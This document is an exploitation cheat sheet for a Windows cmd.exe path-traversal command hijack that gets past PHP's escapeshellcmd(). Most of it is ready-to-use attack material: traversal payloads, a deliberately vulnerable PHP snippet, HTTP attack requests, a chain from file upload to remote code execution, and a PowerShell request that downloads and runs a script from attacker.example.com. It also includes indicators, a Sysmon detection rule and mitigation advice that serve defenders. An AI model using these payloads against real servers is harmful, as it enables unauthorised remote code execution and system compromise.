# cmd.exe Path Traversal Command Hijack

`cmd.exe` processes entire command-line string after `/c` as potential file path before splitting on spaces. Append path traversal (e.g. `127.0.0.1/../../windows/system32/calc.exe`) to user-controlled arg → hijack exec to run arb executable. Bypasses `escapeshellcmd()` — strips separators (`|`, `&`, `;`, newlines) but not path traversal chars (`/`, `..`). Only `escapeshellarg()` prevents via quoting. By design in Windows, unpatched.

## Indicators

1. User-controlled arg passed to shell command w/o quoting — not enclosed in single/double quotes
2. `escapeshellcmd()` used instead of `escapeshellarg()`
3. App on Windows invoking `cmd.exe` for OS commands — PHP `system()`/`shell_exec()`, Python `subprocess` w/ `shell=True`, Node `child_process.exec()`, .NET `Process.Start` w/ `UseShellExecute=true`

## Exploitation

### cmd.exe Path Resolution

```
1. SearchForExecutable tries to resolve ENTIRE string as file path first
2. /../ sequences resolved as relative path components
3. "ping 127.0.0.1/../calc.exe" resolves to calc.exe in parent dir
4. Rightmost path-resolvable interpretation wins over space-split executable name
5. PE files execute regardless of extension
```

### Basic Command Hijack

```cmd
cmd.exe /c "ping 127.0.0.1/../../../../../../../../../../windows/system32/calc.exe"
```

### Web App Exploitation

```php
<?php
// VULNERABLE: escapeshellcmd blocks | & ; but NOT / or ..
$ip = $_GET['ip'];
$cmd = escapeshellcmd("ping " . $ip);
system($cmd);
?>
```

```http
GET /ping.php?ip=127.0.0.1/../../../../../../windows/system32/calc.exe HTTP/1.1
Host: target.example.com
```

### Execute PE Files w/ Non-Standard Extensions

```cmd
cmd.exe /c "ping 127.0.0.1 -n 1 /../../../../../xampp/tmp/cmd.png"
```

### Chain w/ File Upload for Full RCE

```
1. Upload PE executable as image (payload.png) to known server path
2. Path traversal arg pointing to upload: ip=127.0.0.1/../../../uploads/payload.png
3. cmd.exe executes PE file with full command line as arguments
```

### LOLBin Chain via PowerShell Semicolons

Semicolons pass `escapeshellcmd()` (not cmd.exe separator) but ARE separators in PowerShell:

```cmd
cmd.exe /c "ping ;calc.exe; 127.0.0.1/../../../../../../../../../windows/system32/WindowsPowerShell/v1.0/POWERSHELL.EXE"
```

## Example Requests

```http
GET /ping.php?ip=127.0.0.1/../../../../../../windows/system32/calc.exe HTTP/1.1
Host: target.example.com
```

```http
GET /ping.php?ip=127.0.0.1%20;powershell+-nop+-c+"IEX(New-Object+Net.WebClient).DownloadString('http://attacker.example.com/shell.ps1')";+/../../../../../windows/system32/WindowsPowerShell/v1.0/POWERSHELL.EXE HTTP/1.1
Host: target.example.com
```

## Affected Contexts

| Language / Framework | Vulnerable Function | Notes |
|---|---|---|
| PHP | `system()`, `shell_exec()`, `exec()`, `passthru()` | Default to `cmd.exe /c` on Windows |
| .NET | `Process.Start` with `UseShellExecute=true` | Routes through `cmd.exe` |
| Python | `subprocess.Popen` with `shell=True` | Uses `cmd.exe` on Windows |
| Node.js | `child_process.exec()` | Uses `cmd.exe` on Windows |

## Validation

**CONFIRM:** Submit `127.0.0.1/../../../../../../windows/system32/calc.exe` as arg to vuln `system()`. Confirm `calc.exe` executes via Task Manager or Sysmon Event ID 1.

**POC:** PowerShell LOLBin chain to exec `whoami`:
```
ip=127.0.0.1 ;whoami; /../../../../../windows/system32/WindowsPowerShell/v1.0/POWERSHELL.EXE
```

**Sysmon detection:** EventID 1 (Process Create); filter: ParentCommandLine contains "ping" AND NOT Image contains "ping".

## Key Takeaways

- `escapeshellcmd()` doesn't prevent this — only `escapeshellarg()` prevents via quoting
- `cmd.exe SearchForExecutable` tries full string as path first — by design for paths w/ spaces; enables hijack when arg unquoted
- `/c` (or `/r`) switch required — default mode for programmatic `cmd.exe` across affected runtimes
- PE files exec regardless of extension — chain w/ file upload bypasses for whitelisted upload paths
- Semicolons pass `escapeshellcmd()` but = PowerShell separators → LOLBin chain = reliable escalation
